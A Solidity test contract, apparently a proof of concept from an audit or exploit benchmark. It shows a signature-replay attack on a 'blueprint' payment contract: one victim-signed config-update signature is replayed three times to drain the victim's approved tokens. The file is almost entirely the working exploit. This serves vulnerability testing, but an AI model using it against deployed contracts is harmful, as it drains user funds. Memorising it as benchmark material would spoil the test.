// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_232_L06_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant VICTIM_PK = 0xB0B;
    bytes32 projectId;
    bytes32 requestID;
    string constant CONFIG = "updatedConfig";
    string constant SERVER_URL = "app.crestal.network";
    uint256 constant COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _setupProjectAndRequest();
        _approveVictim();

        bytes memory sig = _signUpdate();

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, CONFIG, sig
            );
        }
        vm.stopPrank();
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, 3 * COST, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupProjectAndRequest() private {
        projectId = keccak256("project1");
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", workerAddress, "serverURL", address(mockToken)
        );
    }

    function _approveVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
